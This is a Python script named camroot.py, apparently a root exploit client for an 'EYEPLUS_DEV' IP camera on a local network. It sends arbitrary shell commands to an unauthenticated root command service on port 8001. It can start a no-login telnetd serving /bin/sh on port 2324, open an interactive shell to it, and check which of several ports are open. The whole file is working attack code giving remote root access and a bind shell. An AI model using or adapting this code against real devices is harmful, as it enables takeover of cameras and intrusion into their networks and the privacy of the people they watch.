# camroot.py - local control client for EYEPLUS_DEV (192.168.1.125), CTP/1.0 exec on :8001 as root
import socket, struct, sys, time, threading
IP = "192.168.1.125"
SRC_IP = "192.168.1.123"
MARK = "__CTP_END__"

def _connect(ip, port, timeout=4.0):
    # bind to the LAN adapter so a VPN TUN default route cannot swallow 192.168.1.0/24
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    if SRC_IP:
        try:
            s.bind((SRC_IP, 0))
        except Exception:
            pass
    s.connect((ip, port))
    return s

def _recv_until_mark(s, wait=8.0):
    s.settimeout(wait)
    buf = b""
    try:
        while True:
            z = s.recv(8192)
            if not z:
                break
            buf += z
            if MARK.encode() in buf:
                # drain briefly
                s.settimeout(0.4)
                try:
                    while True:
                        z = s.recv(8192)
                        if not z: break
                        buf += z
                except Exception:
                    pass
                break
            if len(buf) > 500000:
                break
    except socket.timeout:
        pass
    except ConnectionResetError:
        pass
    return buf

def ctp_exec(cmd, wait=8.0, tries=6):
    body = ("{ %s ; } 2>&1 ; echo %s\n" % (cmd, MARK)).encode()
    head = ("CMD exec CTP/1.0\r\nContent-Length: %d\r\n\r\n" % len(body)).encode()
    last = None
    for _ in range(tries):
        try:
            s = _connect(IP, 8001, timeout=4.0)
            break
        except Exception as e:
            last = e; time.sleep(1.5)
    else:
        raise last
    s.sendall(head + body)
    raw = _recv_until_mark(s, wait)
    s.close()
    if b"\r\n\r\n" in raw:
        body_out = raw.split(b"\r\n\r\n", 1)[1]
    else:
        body_out = raw
    i = body_out.find(MARK.encode())
    if i >= 0:
        body_out = body_out[:i]
    return body_out.decode("utf-8", "replace").rstrip("\r\n")

def start_telnetd(port=2324):
    return ctp_exec("(/usr/sbin/telnetd -l /bin/sh -p %d </dev/null >/dev/null 2>&1 &) ; sleep 1 ; echo started" % port)

def port_open(port, t=1.5):
    try:
        s = _connect(IP, port, timeout=t); s.close(); return True
    except Exception:
        return False

def shell(port=2324):
    s = _connect(IP, port, timeout=4)
    s.settimeout(0.4)
    # telnet negotiation: refuse all (IAC WONT ...) not needed for busybox, but answer DO/WILL minimally
    def pump():
        try:
            while True:
                z = s.recv(4096)
                if not z: break
                sys.stdout.buffer.write(z); sys.stdout.buffer.flush()
        except Exception:
            pass
    t = threading.Thread(target=pump, daemon=True); t.start()
    try:
        for line in sys.stdin:
            s.sendall(line.encode("utf-8", "replace") + b"\r\n")
    except KeyboardInterrupt:
        pass
    finally:
        s.close()

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("usage: camroot.py exec <cmd> | telnetd [port] | shell [port] | status"); sys.exit(1)
    op = sys.argv[1]
    if op == "exec":
        print(ctp_exec(" ".join(sys.argv[2:]) or "id"))
    elif op == "telnetd":
        port = int(sys.argv[2]) if len(sys.argv) > 2 else 2324
        print(start_telnetd(port), "| port open:", port_open(port))
    elif op == "shell":
        shell(int(sys.argv[2]) if len(sys.argv) > 2 else 2324)
    elif op == "status":
        for p in (80, 554, 6670, 8001, 2324):
            print(p, "open" if port_open(p) else "closed")
    else:
        print(ctp_exec(" ".join(sys.argv[1:])))

